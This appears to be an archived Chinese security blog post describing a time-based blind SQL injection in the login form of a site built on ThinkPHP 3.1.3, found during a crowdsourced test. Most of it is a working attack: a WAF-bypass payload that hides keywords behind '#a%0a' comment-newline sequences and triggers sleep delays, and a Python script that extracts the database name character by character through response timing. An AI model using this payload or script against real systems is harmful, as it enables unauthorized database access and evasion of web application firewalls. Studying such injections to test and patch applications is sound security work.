---
title: thinkphp3.1.3 sql注入 bypass
author: vuln
blog_name: Ca1s1'Blog
blog_url: https://vuln.top/
source_url: https://vuln.top/posts/thinkphp3.1.3_sql_bypass
published_at: '2022-03-04'
archived_at: '2027-01-01'
category: 01-web-security
tags:
- sql
summary: thinkphp3.1.3 bypass sql注入 这是某次众测发现的漏洞,开始发现是thinkphp3.1.3框架，尝试了下将参数变成数组形式，返回sql报错,之后就尝试绕过waf。 url：http://**/console/
  登陆处存在sql注入 存在漏洞的url：http://**/console/Admin...
license: 版权归原作者所有
content_hash: sha256:416d9b6810709ad64dcf89ae77f090e9d8155fe09fb2b9cc7c8d48e05fca78e9
---

> **原文标题**：thinkphp3.1.3 sql注入 bypass
> **作者 / 博客**：vuln（[Ca1s1'Blog](https://vuln.top/)）
> **原文链接**：<https://vuln.top/posts/thinkphp3.1.3_sql_bypass>
> **发布日期**：2022-03-04 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# thinkphp3.1.3 bypass sql注入[⌗](#thinkphp313-bypass-sql注入)

这是某次众测发现的漏洞,开始发现是thinkphp3.1.3框架，尝试了下将参数变成数组形式，返回sql报错,之后就尝试绕过waf。

url：`http://**/console/`

登陆处存在sql注入

存在漏洞的url：`http://**/console/Admin/Index/Login.shtml`

1、*account*参数存在*sql注入*，通过`#a%0a`可bypass waf 如下语句可造成10秒延迟，验证注入

```
account[]=exp&account[1]=))#a%0aunion(#a%0aselect#a%0a(#a%0aselect#a%0asleep#a%0a(10))#a%0afrom#a%0a(select#a%0asleep#a%0a(10))a)#
```

2、编写脚本获取数据库名:

```python
import requests
import time

u = "http://**/console/Admin/Index/Login.shtml"

strs = "ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789abcdefghijklmnopqrstuvwxyz"
strs = "abcdefghijklmnopqrstuvwxyz0123456789_"

headers = {
	"Cookie":"PHPSESSID=xxx"
}

sess = requests.session();
sess.headers=headers

xixi =""

def check(i,s,times=1):
	t1 = time.time()
	data = {
		"account[]":"exp",
		"account[1]":"))union#a\n(select#a\n(1)from#a\n(select if#a\n(lower((mid((database()),"+str(i)+",1)))='"+s+"',sleep#a\n(4),0))a)#",
		"password[]":"6a",
		"verify":"6677",
	}
	print(s)
	r = sess.post(u,data=data,proxies={"http":"http://127.0.0.1:8080/"})
	t = time.time()-t1
	if t>4:
		if times==1:
			return check(i,s,times+1)
		return True
	return False

for i in range(len(xixi)+1,50):
	for s in strs:
		if check(i,s)==True:
			xixi=xixi+s
			print(xixi)
```
